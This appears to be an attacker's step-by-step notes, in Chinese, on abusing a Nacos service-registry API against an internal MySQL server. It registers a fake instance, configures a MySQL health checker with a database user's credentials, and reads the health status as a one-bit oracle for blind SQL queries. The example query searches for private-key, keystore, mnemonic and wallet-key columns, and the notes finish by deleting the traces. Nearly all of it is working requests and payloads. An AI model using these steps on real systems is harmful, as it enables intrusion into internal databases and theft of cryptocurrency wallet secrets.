# 各步骤（perl/curl 均可；内网无 curl 时用 perl IO::Socket 手搓 HTTP）

## 注册实例
POST /nacos/v1/ns/instance?serviceName=artx_probe&ip=10.10.9.142&port=3306&ephemeral=false&clusterName=DEFAULT
→ ok

## 设 MYSQL 健康检查器（healthChecker 需 URL 编码）
PUT /nacos/v1/ns/cluster?serviceName=artx_probe&clusterName=DEFAULT&checkPort=3306&useInstancePort4Check=true&healthChecker=%7B%22type%22%3A%22MYSQL%22%2C%22user%22%3A%22seataUser%22%2C%22pwd%22%3A%22...%22%2C%22cmd%22%3A%22select%201%22%7D
→ ok

## 读状态
GET /nacos/v1/ns/catalog/instances?serviceName=artx_probe&clusterName=DEFAULT&pageNo=1&pageSize=10
→ {"list":[{"healthy":true,...}]}

## 条件探针（1 bit）
cmd = SELECT IF((SELECT COUNT(*) FROM information_schema.columns WHERE column_name REGEXP 'private_?key|keystore|mnemonic|wallet_?key')>0,1,(SELECT 1 UNION SELECT 2))
→ healthy=true 表示条件为真；healthy=false 表示条件为假（1242 Subquery returns more than 1 row）

## 清理
DELETE /nacos/v1/ns/instance?serviceName=artx_probe&ip=10.10.9.142&port=3306&ephemeral=false&clusterName=DEFAULT
DELETE /nacos/v1/ns/service?serviceName=artx_probe&groupName=DEFAULT_GROUP&namespaceId=public